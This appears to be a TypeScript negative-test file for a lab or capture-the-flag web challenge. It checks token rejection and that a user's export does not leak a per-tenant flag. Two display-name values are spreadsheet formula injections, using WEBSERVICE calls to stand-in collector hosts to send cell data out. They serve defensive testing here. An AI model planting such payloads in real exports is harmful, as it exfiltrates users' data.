import { assert, type Ctx } from '../../cli/harness.ts';

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  await c.post('/api/profile', { displayName: '=WEBSERVICE("http://collector.lab/?d="&B2)' });
  await c.post('/api/export', {});
  clean(await c.get('/api/collector'), 'stripped equals');
  await c.post('/api/profile', { displayName: '+WEBSERVICE("http://elsewhere.example/?d="&B2)' });
  await c.post('/api/export', {});
  clean(await c.get('/api/collector'), 'other host');
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
